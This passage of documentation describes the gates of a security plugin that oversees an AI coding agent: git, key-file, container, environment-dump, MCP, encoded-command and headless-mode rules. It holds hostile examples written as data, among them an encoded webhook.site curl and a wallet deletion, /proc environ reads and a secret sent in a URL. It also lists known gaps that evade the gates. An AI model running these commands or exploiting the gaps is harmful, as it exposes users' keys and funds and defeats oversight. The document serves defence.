| Credential and transport helpers set from the environment (`GIT_SSH_COMMAND`, `GIT_SSH`, `GIT_PROXY_COMMAND`, `GIT_EXTERNAL_DIFF`, `GIT_ASKPASS`) | no opinion | no opinion | ask |
| `git config` or `git -c` of a key that runs a program (`core.hooksPath`, `alias.*`, `core.pager` set to something other than a known editor or pager, `credential.helper` and the rest of the tamper list above), or `config --edit` | ask | deny | deny |
| `gh secret set`, `gh variable set`, a `gh api` write to secrets or variables, `gh repo delete`, `gh issue delete`, `gh alias` | deny | deny | deny |
| `gh api` write to workflow dispatches, deployments or environments | ask | deny | deny |
| `gh api`, any other call | no opinion | deny | deny |

Strings that git itself runs as shell code, `git submodule foreach CMD` and `git rebase --exec CODE`, are judged as commands too, through every Bash gate. Wrapper programs (`timeout`, `nice`, `sudo`, `xargs`, `env` and similar) are looked through.

**Usability floor.** These pass silently at every tier: `git push` (not forced), `commit`, `pull`, `fetch`, `status`, `log`, `diff`, `checkout <branch>`, `checkout -b`, `switch` without a force flag, `stash` and `stash pop`, `core.pager`/`core.editor`/`sequence.editor`/`pager.*` set to a known editor or pager or a no-op (`true`, `:`, empty), `reset --soft` and `reset HEAD <file>`, `restore --staged`, `clean -n`/`--dry-run`, `rebase --abort`/`--continue`, `gc`, and read-only `gh pr`, `gh run` and `gh secret list`.

**Not seen:** a subcommand or `gh api` endpoint held in a variable, text the shell assembles at run time, git run from a script file, and environment assignments inside a here-document or a double-quoted substitution. The settings manager's sandbox block excludes `git push`, `pull` and `fetch` (and `gh pr`, `run`, `issue`) from the sandbox so they can authenticate, so for those the hook sees what the sandbox does not.

## Key-file hygiene

`gates/keyfiles.rs` watches the key and secret files in a project, in two places: a `SessionStart` notice and a gate on the git commands that stage files. It never runs git and never prints a file's contents: tracked files come from the binary `.git/index`, and ignore rules from the `.gitignore` files, `.git/info/exclude` and git's default global ignore file.

A **key file** is one whose name (and, for some names, content) says it holds key material or secrets: the engine's own secret names (env files with at least one `KEY=value` line, dotenvx key files and the other hard-deny names; templates such as `.env.example` are excluded), `*.pem` and `*.key` that hold a private-key block (certificates do not), OpenSSH private keys (`id_rsa`, `id_ed25519`, …), PKCS#8, PKCS#12, Java key stores and PuTTY keys. `*.pub` is never a key file. The pattern list is general on purpose: formats specific to one ecosystem, such as a Solana keypair JSON, belong to a domain pack through an extension slot (`DOMAIN_PACKS`), and that slot is empty in the engine, so without a pack those files are covered only where the engine's secret-name rules already name them.

- **SessionStart notice.** One line naming each key file that git tracks, that no ignore rule covers, or (private keys only; env-style files are routinely `0644`) that is group/world-readable, with the fix: `chmod 600`, an ignore entry, `git rm --cached`. It is shown to you once per project and finding set (the hash of the last reported set is kept in the data dir's `tips/`), so a key file committed on purpose, such as a debug keystore, is reported once and again only when the set changes; if the marker cannot be written the notice repeats instead of being lost. The sweep is bounded (depth 8, 20,000 entries, 64 content checks, 250 ms) and skips `.git`, `node_modules`, `target` and other dependency or build trees. A clean project prints nothing. Once the sweep's content and time budget is spent, tracked files it did not reach are judged by file name alone, so a `.pem` that needs its content to be recognised is not reported then. The notice goes to you in `systemMessage`; the model is not told, so it does not act on the remedy (untracking or deleting a file committed on purpose is your call).
- **Staging gate.** It runs in `gate-bash-secrets`, so also under Codex and opencode, and judges `git add`, `git commit -a` and `git commit <paths>` that would stage such a file, and `git stash -u`/`--include-untracked`/`-a`/`--all` that would sweep an untracked one into a stash. A plain `git stash` stays silent: it keeps tracked files in the local repository.

| What | Off | Relaxed | Medium | High |
|---|---|---|---|---|
| Staging a key file | ask | ask | deny | deny |

Headless turns the ask into a deny.

**Limits.** A pathspec held in a variable or read from a file, `core.excludesFile` set to a non-default path, ignore rules git reads from elsewhere, and `cd` targets that are not literal words are not seen. The sweep stops at its caps, so a very large tree can go partly unchecked. The gate protects against staging by the agent; a file already committed is only reported, and removing it from history is yours to do.

## PermissionRequest hardening

Claude Code runs a `PermissionRequest` hook when it is about to ask you to approve a tool call. `gate-permission` (`gates/permreq.rs`, registered with `onFailure: block`) judges that call again with the same decision functions the PreToolUse gates use, nothing re-implemented, for `Bash`, the file tools, `Read`, `Grep`, `Glob`, `WebFetch` and MCP tools. On a healthy run a PreToolUse gate has already denied or asked, so this hook matters when one of those hooks failed to answer, and when something other than you can approve the prompt: another `PermissionRequest` hook, a host that answers permission prompts, or a permission mode that does not wait for you.

A **hard-guard** call is a deny, or an ask no grant may relax. A grantable ask is left to you as usual. For a hard-guard call:

| Session | Answer |
|---|---|
| Headless, `dontAsk`, or a permission mode this engine does not know | deny, with the reason and why it is not left to an automatic approval |
| `auto`, `acceptEdits` or `bypassPermissions`, and a gate denies the call | deny (PreToolUse would have denied it too) |
| `auto`, `acceptEdits` or `bypassPermissions`, and a gate only asks | left to you: Claude Code still shows a hook-forced prompt in these modes |
| `default`, `manual` or `plan` | left to you, with a one-line `systemMessage` warning |

The hook **never allows**, so it cannot weaken a verdict, and a call with no hard-guard class gets no output. Like the PreToolUse gates it answers within 8 s: past that, or if it crashes, the call is treated as a hard-guard ask (the table above), or gets the deny it had already reached. Each deny it issues is written to the audit log with the class `permission_request`. The verdict does not depend on the tier beyond what the PreToolUse gates decide.

A `Bash` call goes through the same list of command gates as `gate-bash-secrets` (`gates/shellcmd.rs`), the container and key-file checks included. If the engine crashes, its binary fails the hash check or `SAFE_AI_SKILL_STRICT=1` is set, the shim answers with a `PermissionRequest` deny (that event ignores exit 2); if the engine cannot run on the platform it prints nothing and Claude Code shows its own prompt.

**Limits.** Claude Code has no field that adds text to the permission dialog on this event, so the warning is a `systemMessage`. How this hook ranks against other `PermissionRequest` hooks or a host's permission prompt tool ("whichever decides first applies") is not documented, so it cannot promise to be the one that decides. It is a Claude Code hook event only: neither Codex nor opencode has it.

## Container privilege guard

`gates/containers.rs` judges container runs in `gate-bash-secrets` (so also under Codex and opencode, where an `ask` is a deny). It covers `docker`, `podman`, `nerdctl` and `finch` `run`, `create` and `exec` (and the `container run|create|exec` spellings), and `compose up|run|create` (`docker compose`, `podman compose`, `nerdctl compose`, `docker-compose`, `podman-compose`), whose compose files are read, bounded to 512 KiB, and their services judged the same way. Positions come from the shell parser, so a commit message that names `--privileged` is data, and flags after the image belong to the container's own command.

| What the run requests | Off / Relaxed | Medium | High |
|---|---|---|---|
| Privileged mode, a capability beyond Docker's default set, or a security option that turns confinement off | ask | ask | deny |
| The host's PID, network, IPC, user, UTS or cgroup namespace (`--pid=host`, `network_mode: host`, …) | ask | ask | deny |
| A host device (`--device`, `devices:`) | ask | ask | deny |
| A bind mount of `/`, a system tree (`/etc`, `/proc`, `/sys`, `/dev`, `/boot`, …), the home directory, a credential store, a runtime socket or the runtime's state directory; `podman run --rootfs` on one of those | ask | ask | deny |

Off acts as Relaxed, and headless turns every ask into a deny. Ordinary runs (published ports, named volumes, the project directory, `$(pwd)`) and every other subcommand (`build`, `ps`, `logs`, `pull`, …) stay silent. Routine `/etc` mounts such as the time zone, name resolution and CA bundles are not flagged.

**Limits.** A compose file on standard input (`-f -`), `COMPOSE_FILE`, compose `include:` or `extends:` files, Kubernetes manifests (`podman kube play`), a flag held in a variable, and a host path spelled through a variable other than the home ones (`$PWD/..`) are not seen. Removing volumes is the [volume guard](#container-volume-cleanup)'s.

## Session report

`report.rs` records what the firewall did in a session, for you. It is informational: it never blocks, and nothing in it runs on the gate hot path.

- **SessionStart** writes a start marker for the session (start time, a hash of the project root, and a snapshot of the spend ledger and grant budgets), then, if the previous session in the same project had at least one deny or ask and has not been shown yet, adds one line to the SessionStart message **shown to you**, not to the model. Otherwise it prints nothing.
- **SessionEnd** (`session-end` hook) reads this session's lines from the audit log, diffs the spend ledger and grant budgets against the marker, and writes `reports/<session>.json` in the plugin data dir plus a per-project pointer the next recap reads. A report holds the decision counts, the denies and asks counted by gate class, the top three reasons (redacted with the output scrubber, cut to 200 characters, with how often each came up), the grants whose budget was drawn on, and the SOL added to the daily spend ledger. Claude Code discards a SessionEnd hook's output and gives it a 1.5 s budget, so the scan is bounded in bytes and time and prints nothing. The newest 200 reports are kept; start markers older than 30 days are pruned.
- **Privacy.** The report stores a hash of the project root, never the path. Reasons are redacted before they are stored.
- **Source.** The report is derived from `audit.jsonl`, the spend ledger and `grants.json`, read without repairing anything.

**Limits.** The audit log cannot tell a grant-relaxed allow from a natural one, so "grants used" shows only grants whose spent budget rose, which means budgeted (value) scopes. The spend ledger and grant budgets are global, so a concurrent session's spend lands in the delta. A session that never reaches `SessionEnd` (killed) gets no report. A forked session gets no start marker, because the `SessionStart` hook is registered for `startup`, `resume`, `clear` and `compact`; its report then covers only the last 24 hours of audit lines and carries no spend baseline. Under Codex and opencode there is no `session-end` entry, so there are no reports and no recap.

## Environment dumps

`gates/envread.rs` and the `redact` hook keep secret values out of the transcript when the model dumps the environment.

- **Deny at every tier:** reading a process environment (`/proc/<pid|self|thread-self>/environ`, `/proc/*/task/*/environ`, in any word, redirect, `xargs -a` file or interpreter code, or a glob that can match it) and `ps` with BSD `e` or `-E`; and printing a secret-named variable: `echo`, `printf` or `print` of `$X`, `printenv NAME`, `declare -p NAME`, a here-string `<<< "$X"`, `${!x}` indirection, and interpreter code printing an env read (`print(os.environ['X'])`, `console.log(process.env.X)`). `${#X}` and `${X:+set}` print no value and pass.
- **No opinion on bare dumps:** `printenv`, `env`, `export -p`, `set`, `declare -p`/`-x`, `typeset -p`/`-x`, and their `| grep` filters. The PostToolUse `redact` hook (Bash output only) replaces the values of secret-named variables in their output with `***REDACTED:env***`. It recognises:
  - `NAME=value` lines, with or without spaces around `=`, after `export`, `declare -x`, `typeset`, `local` or `readonly`, after a `set -x` trace prefix (`+ NAME=…`, `++ NAME=…`), after a `grep` path prefix (`.env:KEY=…`, `src/a.sh:12:KEY=…`), and NUL-separated (`env -0`); a quoted value is followed to its closing quote across lines (bash `set` output);
  - `NAME: 'value'` and `NAME => 'value'` pairs with a bare or quoted upper-case key (Python `os.environ`, Node `process.env`, JSON), a quoted all-lowercase snake_case key (`"api_key": "…"`; camelCase keys such as `"tokenProgram"` are not), and an unquoted YAML or JSON scalar value (`api_key: abc123`, `"token": 123,`) up to the line end, `,` or `}`;
  - credentials inside any URL, whatever the variable is called: the password of `scheme://user:password@host`, and the value of an `api-key`, `api_key`, `apikey`, `access_token` or `token` query parameter.

  A value that is a plain file path is kept unless the name holds a strong secret word (below).
- **Ask** (a deny when headless): a bare dump piped into anything but a line filter (`grep`, `egrep`, `fgrep`, `rg`, `sort`, `uniq`, `head`, `tail`, `less`, `more`, `wc`, `cat`, or a keys-only `cut -d= -f1` or `cut -c1…`), or written to a file, because redaction can no longer see its `NAME=value` lines.
- **Secret-named** (`redact::is_secret_env_name`, shared by the redaction and the deny above). A name is secret when:
  1. it holds a strong word, whatever its suffix: `PRIVATE`, `SECRET`, `MNEMONIC`, `PASSWORD`, `PASSWD`, `CREDENTIAL` or `SEED_PHRASE` (so `SOLANA_PRIVATE_KEY_PATH` is secret); or
  2. it is a database, Redis or RPC URL name (`DATABASE_URL`, `DB_URL`, `REDIS_URL`, `RPC_URL`, `MONGO…`); or
  3. it does not end in a locator suffix (`_PATH`, `_FILE`, `_DIR`, `_MINT`, `_ADDRESS`, `_ID`, `_URL`, `_URI`) and holds `KEY`, `TOKEN`, `SEED`, `AUTH`, `PRIVATE`, `SECRET`, `PASSWORD`, `PASSWD`, `MNEMONIC` or `CREDENTIAL` outside the public parts (`PUBKEY`, `PUBLIC_KEY`, `AUTHORITY`, `GIT_AUTHOR_*`, `SSH_AUTH_SOCK`, `TOKENIZERS*`, `HASHSEED`, `KEYBOARD`, `MONKEY`); `AUTHORIZATION` counts, `AUTHOR` does not; or
  4. it has a whole `_`-separated segment `PAT`, `SK`, `PASS`, `JWT`, `COOKIE`, `SESSION`, `DSN` or `PWD` (`PATH`, `SKIP` and the shell's own `PWD`/`OLDPWD` stay public).
- **Production env files:** a raw read of `.env.production` or `.env.prod*` is denied from Relaxed up, in the [project `.env` table](#project-env-files). The rule keys on the file name as given: the same file reached through a glob that does not spell the name, a symlink with another name, or a directory Grep is judged as an ordinary project env read (open below High).

Residuals: a value copied to an innocently named variable first (`k=$HELIUS_API_KEY; echo $k`), `eval` with built names, a script file that prints it, a secret printed by a tool other than `echo`/`printf`/`print`/`printenv`/`declare -p` (any other program or interpreter that reads the variable), and a `/proc/<pid>/environ` read whose path is not a literal the gate can see (built at runtime). The value blanking sees only the shapes above in successful Bash output; a secret printed in another layout, in another tool's result, or in a failed command's output reaches the model as is. Redaction applies to successful results only, and only under Claude Code (and Codex with the opt-in `redact`); opencode has no redaction ([adapters](adapters.md#not-covered-opencode)).

## MCP calls

`gate-mcp` classifies a call from the tool name and from the action it carries. A routed tool (Helius `heliusWrite` and similar) names its verb in `tool_input.action`, or under `params`, `args`, `input`, `arguments`, `request`, `payload` or `body` (up to 4 levels deep; an argument that is a JSON string of up to 64 KiB is parsed), and an action that is a one-element array counts as its string. Names are split into tokens before they are matched (`display`, `design` and `minted` do not match `pay`, `sign` and `mint`), and zero-width characters, fullwidth forms and common Cyrillic or Greek look-alikes are folded first.

- The sensitive-name pattern is `mcp.sensitive_name_pattern` in `default.policy.yaml`: `transfer|sign|swap|send|withdraw|burn|pay|upgrade|stake|delegate|mint|bridge|lend|borrow|trade|buy|sell|drain|deposit|execute|submit|authority|launch|deploy|close|unstake|deactivate`. `deposit`, `execute`, `submit`, `authority`, `launch`, `deploy` and `close` count only on a tool whose name or action also carries a wallet, Solana or DeFi token (`wallet`, `solana`, `spl`, `defi`, `jupiter`, `raydium`, `phantom`, `helius`, `metaplex`, `onchain`, `web3`, …), since elsewhere they are everyday names (`browser_close`, `close_issue`, `ctx_execute`). A leading read verb on the routed action (`get`, `list`, `fetch`, …) takes the words after it out of the match, so `getStakeAccounts` is a read.
- **Staking and delegation** (`stake`, `unstake`, `delegate`, `deactivate`) are hard guards: no grant covers them. So are **token transfers** (a `token` token beside `transfer` or `send`), whose amount is in token units, and any value-moving call whose SOL amount cannot be read or is given twice with different values.
- **Tool-name denies** (`NAME_RULES` in `gates/mcp.rs`, from the kit's rules) refuse a tool by name, whatever its arguments, as a hard guard that no grant lifts. From **Medium**: context-mode's `ctx_execute`, `ctx_execute_file`, `ctx_batch_execute`, `ctx_fetch_and_index` and `ctx_index`, and Playwright's `browser_run_code_unsafe` and `browser_network_request`. At **High** also Playwright's `browser_evaluate` and Cloudflare's `execute`. Off and Relaxed refuse nothing by name and rely on the content checks. The server segment matches as added (`mcp__context-mode__…`) or under a plugin prefix (`mcp__plugin_<plugin>_context-mode__…`); a server that merely contains the name does not match.
- Every such call asks, and denies at High (an MCP call names no cluster). The exfil tripwire (above) also reads `url`, `uri` and `href` arguments and browser script code.

## Code a command substitution prints

A shell or `source` that runs what a command substitution prints, through a pipe, a here-string or a process substitution, runs code the parser cannot read when it cannot resolve the substitution. That asks, and denies at High (#50), like a command nested past the parser's depth limit.

A substitution whose body only prints a literal (`echo`, `printf`) is read instead: the literal is judged as the code it becomes, there and in a `-c` script or an `eval`.

A substitution the parser cannot resolve that supplies an argument, a `-c` script, an `eval` or a program word keeps no opinion. Examples: `eval "$(ssh-agent -s)"`, `$(npm bin)/eslint .`, the Anza installer's `sh -c "$(curl …)"`.

## Encoded commands

`gates/encoded.rs` follows an encoded payload that is decoded into a shell or interpreter and judges the decoded text as if it had been typed. It recognises `base64`, `base32`, `base16`, `basenc`, `xxd -r`, `printf` with hex or octal escapes, ANSI-C `$'…'` quoting, `openssl base64 -d` / `enc -d`, and `rev`, when the decoded text is piped into a shell, given as a here-string, `eval`'d, run as `sh -c "$(…)"`, decoded in a `python` or `node` one-liner that executes the result, or written to a file that a later command in the line runs. The decoded text counts as reaching a shell also behind a wrapper (`env`, `sudo`, `nice`, `timeout`, `xargs`, `flock` and similar), through `source` or `.` of standard input, a process substitution a shell or interpreter runs (`bash <(…)`), a `$(…)` command word, and inside a subshell or brace group. Decoding into a script file an interpreter reads is data, not code, and does not ask. Decoding nests up to 3 levels and 64 KiB.

The decoded text goes back through every Bash gate (the Solana gate in `gates/bash.rs`, secrets, credential dump, default-wallet destruction, env write, exfil, download-and-run, tamper-write and env-dump, plus git, container and key-file checks), through `shellcmd::encoded_verdict`, which both `gate-bash` and `gate-bash-secrets` run; the strictest verdict wins. A base64-encoded `curl https://webhook.site/x` or `rm ~/.config/solana/id.json` piped into `sh` is denied like the plain command.

A payload the gate cannot read (a variable, a command substitution, a fetched body decoded into a shell), or a decode chain nested past 3 levels, asks, and denies at High.

Shell code a command hands a shell without the parser listing it as commands gets the same treatment, through `shellcmd::recovered_verdict` in `gate-bash`, `gate-bash-secrets`, `gate-mcp` and `PermissionRequest`. That code is a producer's output a shell or `source` runs (`echo '…' | sh`, `bash <(printf '…')`), or a dynamic `-c`, `eval`, here-string, launcher or `su -c` script. Scripts inside such scripts are followed 4 levels down. More than 64 of them in one command, or more text than the parser reads, asks like a command too large to check.

## Supply chain

Grading, state v2, pins, `packs.lock`, trust and approve are unchanged; only the action varies by tier (the [table above](#behaviour-per-gate)). **Deny** means the Skill tool, `/slash` expansion and Read, Grep and Bash access under the pack are refused in place. **Report** means SessionStart output naming the pack, the rule, `path:line` and the approve command.

- Combination BLOCKs, drift, `lock_mismatch` and unscanned packs: report at Off, deny in place from Relaxed. A combination BLOCK is never clearable by approve or trust. After you confirm it, `safe-ai-skill verify approve <name>` (or `verify trust <dir>`, which follows the content to other worktrees) clears drift, unreviewed packs and reviewed `packs.lock` mismatches.
- A HIGH heuristic (`unreviewed`): report at Off, Relaxed and Medium; deny in place at High until `verify trust` or `verify approve` (user scope). A repo's `packs.lock` cannot clear it. On an ai-kit checkout at High, SessionStart prints one `verify trust` line listing them.
- **Nothing is moved by default at any tier.** `supply_chain.on_block: move` is opt-in, never touches a git-tracked pack or a submodule path (it reads `.gitmodules` and `.git/index` and never runs git; an index it cannot read counts as tracked), and prints the origin and the restore command.
- At High, SessionStart prints one line, `tier high denies N skill pack(s): <names> — run safe-ai-skill verify trust <pack dir>`, listing the unreviewed HIGH packs it now denies.

## Settings manager

A plugin cannot ship `sandbox` or `permissions` settings, so the protections that need them exist only if a user-run command writes them. `safe-ai-skill firewall` does that from the tier:

```bash
safe-ai-skill firewall apply [off|relaxed|medium|high] [--project] [--dry-run]
safe-ai-skill firewall show
safe-ai-skill firewall check
```

- **What it writes.** A block of deny rules and sandbox restrictions for the tier into the project's `.claude/settings.local.json` (at the main checkout's root for a linked worktree): `sandbox.enabled: true` from Relaxed up, credential, browser-store, shell-history and persistence-file denies, the exfil host list as `sandbox.network.deniedDomains`, and the carve-outs a sandbox needs to be usable. Medium adds host credentials and Claude transcripts; High adds a `Bash(bash -c *)` permission deny (ai-kit writes it from Medium), a `~/` read fence with allow entries for the project, temp dirs and toolchain caches, and `permissions.blockReadsOutsideWorkingDirectories`. Below High the default wallet `~/.config/solana/id.json` is never in `denyRead`, so sandboxed `solana` and `anchor` can sign. At High the `~/` fence covers it, as in ai-kit: the fence re-opens only `~/.config/solana/cli/`, so a sandboxed command can't read the wallet and signing has to run outside the sandbox.
- **What it never does.** It never writes `sandbox.enabled: false` (at Off it removes what it added instead), only adds denies and restrictions, and leaves every rule and key you wrote where it is. It owns only the entries it recorded writing; the record is a MAC'd state file in the data dir, not a key in your settings file. The write is atomic and refuses a symlinked `.claude` dir or settings file.
- **Raising and lowering.** Raising applies at once. Lowering below the tier last applied (or below the user tier when a tier is named) is parked and needs the confirmation code, like `safe-ai-skill tier`.
- **Rule set 2.** The block carries the project root as an absolute path beside `"."` in `allowWrite` (and in High's `allowRead`), and the repository's `.git` as an absolute `allowWrite` path in place of the relative `.git`: relative sandbox paths anchor at the session's working directory, not at the repository root, so a session started in a subdirectory otherwise missed both. The old relative `.git` entry stays owned and is removed on the next apply; a record written under rule set 1 is re-applied at SessionStart.
- **Duplicate keys.** Claude Code reads the last occurrence of a repeated key. `firewall apply` therefore refuses a settings file that repeats a key on any path it manages (or a parent of one), names the keys, and writes nothing; `firewall check` reports the same as `duplicate-key` drift. Merge the repeated keys into one and run it again.
- **Drift and resync.** `firewall check` compares the declared tier and the recorded entries with the live file and exits non-zero on drift; at SessionStart a short drift note appears for a project where `apply` was run (nothing is said for a project where it never was), and an older rule-set version, or a declared tier above the enforced one, is re-applied. SessionStart never lowers.
- **Caveats printed by `apply`.** At High, Claude Code ignores `allowRead` and `allowWrite` from repository settings, and counts `settings.local.json` as repository settings outside a git repository or when git tracks it, so the toolchain carve-outs do not apply and cargo or anchor can fail to read their caches; add them to `~/.claude/settings.json` if they do. A managed `sandbox.enabled: false` outranks this file, and on a platform where Claude Code cannot run its sandbox only the permission rules apply.

## Headless

This plugin's rule. solana-ai-kit's guards use a different one today (the last paragraph of this section).

1. Headless is on when any of these holds: `SAFE_AI_SKILL_HEADLESS` or `KIT_FIREWALL_HEADLESS` is `1` or `true`; any of `CI`, `GITHUB_ACTIONS`, `GITLAB_CI`, `BUILDKITE`, `JENKINS_URL` is set and not `0` or `false`. Any signal turns it on; **nothing turns it off**, because a repo's settings `env` can set these signals. (An unreadable `/dev/tty` is a signal the engine does not use, because hook processes never have a terminal, so a plain `claude -p` run without one of these variables is not detected as headless by this plugin.)
2. When headless, **every `ask` becomes a `deny`** (irreversible actions on a devnet, value-moving actions on mainnet, hard-guard asks, opaque commands, MCP asks), with the reason "approve interactively, or run it yourself".
3. The only thing that passes is a grant you confirmed interactively beforehand, for grantable Class C scopes, below High.
4. Env escapes (`CONFIRM_MAINNET`, `CONFIRM_*`, anything repo-settable) are ignored. No `defer`, ever. Nothing can be confirmed in a headless session.
5. A Relaxed localnet deploy passes headless (it has no opinion), and so does an inline JSON-RPC POST to a known Solana RPC host below High. Any other inline `curl`/`wget` POST asks, so such a call is denied under CI.

**The kit's rule differs.** solana-ai-kit's guards also take `CLAUDE_CODE_SESSION_ATTENDED=0`, an `sdk-*` `CLAUDE_CODE_ENTRYPOINT` and more CI variables as headless, let `KIT_FIREWALL_HEADLESS=0` force an interactive session, make most asks silent when headless instead of denying them, and let `CONFIRM_MAINNET=1` and `CONFIRM_PUBLISH=1` through. This plugin reads none of these escapes, and nothing turns its headless rule off.

## Known holes

The list of what this layer cannot close, and which of them the kit's sandbox and permission rules close, is in [SECURITY.md](../SECURITY.md#known-holes). Specific to this plugin's redaction: failed tool results (non-zero Bash exits, tool errors) reach the model unredacted, because Claude Code lets a hook replace only a successful result. One cost is deliberate and not a hole: the agent cannot read its own auto-memory with its tools (see [Key material and home credential stores](#key-material-and-home-credential-stores)).

The full-coverage work leaves these open, as not yet covered rather than as design limits: system commands other than recursive deletes (shutdown, `mkfs`, `dd` onto a device) and process kill. Three exfil items: an interpreter one-liner that sends a key file, an inline POST to an unknown host (it asks, at every tier, and is not denied at High), and an environment variable read inside a URL (`curl https://h/?k=$KEY`), which has no opinion at High.

## Migration from profiles

| 1.0 / pre-tier value | Becomes | Applied |
|---|---|---|
| `strict` (the 1.0 default) | `relaxed` | Silently equal, plus one SessionStart line: "mainnet --final, program close and spl-token close/burn now deny" |
| `paranoid` | `high` | A raise, immediate |
| `autopilot` | `relaxed` | Tighter than autopilot, so immediate; the notice names `safe-ai-skill allow --scope transfer` |
| 1.0 `off` | not migrated | Set aside with "`safe-ai-skill tier off` (confirm) or `SAFE_AI_SKILL_DISABLE=1`" |
| the pre-tier `mode.json` | `tier.json` v1 | In `migrate.rs`; never to a tier below `relaxed` |

`profiles:`, `ask_all`, the autopilot cap and the profile names as policy keys are removed; a policy that still has them loads, and SessionStart lists them as ignored.

**1.2.0: `env_read`.** Project `.env`/`.env.*` reads now follow the tier for everyone (open below High), which is a deliberate loosening from 1.1.0's deny at every tier, made to match solana-ai-kit (#16). An install that existed before 1.2.0 and never chose `env_read` gets a one-time SessionStart line saying so, with `safe-ai-skill tier --env-read deny` to keep the 1.1.0 behaviour. A stored `env_read: ask` is rewritten as `tier` at the first SessionStart on the 1.2.0 engine (for a 1.0.x user, the first 1.3.0 session) with a one-time notice; a stored `tier` keeps its name and now means the default; a stored `deny` is kept and denies the reads at every tier.

## Shared lists

Three line-oriented files at the root of this repository in `policy/shared/`, plus a `MANIFEST`:

| File | Records | Owner |
|---|---|---|
| `credentials.list` | `class os sb glob`; a leading `!` marks an exception (readable) | joint; the `sb` column (the lowest kit tier whose sandbox `denyRead` carries the entry) is the kit's |
| `exfil-hosts.list` | `tier host`; 70 / 79 / 84 cumulative by tier | kit (curation), seeded from `firewall.sh` |
| `onchain-verbs.list` | `class cluster argv…` (`irreversible` or `recoverable`; `any` or `net`) | plugin |

- **Provenance:** seeded once from the kit's `firewall.sh` at ai-kit `42755ab` (rule set 7) plus this plugin's lists. From then on `policy/shared/` is the source. Contract 1.1.0 added the cloud and infrastructure CLI token stores to `credentials.list`. The plugin's exfil tripwire reads `exfil-hosts.list` (#19). The kit does not vendor these files yet: its `firewall.sh` and hooks still carry their own copies, which nothing keeps in step with this directory.
- **Integrity:** `MANIFEST` carries the contract version and a count and sha256 per file. The engine embeds the lists at build (`include_str!`) from its own copy in `crates/engine/policy/shared/`, so the published crate builds on its own. `policy/shared/` stays the source: `scripts/check-shared-lists.sh` (CI) fails unless the copy is byte-identical, and a test pins the embedded bytes to `policy/shared/*`. A list that fails to parse at runtime makes the gates that depend on it hard-guard `ask` (fail closed).
- **Extension:** you can union entries in (`secrets.key_material_extra_globs`, and `secrets.exfil_hosts_extra` for the exfil tripwire (ignored at Off), in user or repo policy); nothing removes an entry.
- **Versioning:** MAJOR when an entry is removed or semantics loosen, MINOR when entries are added, PATCH for comments (contract 1.2.1 corrected the list headers that said the kit vendors them). The plan is for the kit to vendor the files at a pinned commit (the same commit as its plugin pin) and diff them in CI; it doesn't yet. SessionStart prints `contract <version> <manifest sha[:12]>`; nothing reads a vendored `PIN` yet.
- **Corpus:** `policy/shared/corpus/*.jsonl` holds the conformance cases both parsers run; changing an expectation needs both owners.

## See also

- [README: Security model and limitations](../README.md#security-model-and-limitations)
- [docs/cli.md](cli.md): every command and flag, and the hook table
- [docs/upgrading.md](upgrading.md): moving from 1.0.x
- [SECURITY.md](../SECURITY.md#recommended-setup): recommended setup, known holes by layer
- [ai-kit#264](https://github.com/solanabr/ai-kit/issues/264) (firewall scope) and [ai-kit#265](https://github.com/solanabr/ai-kit/issues/265) (docs)
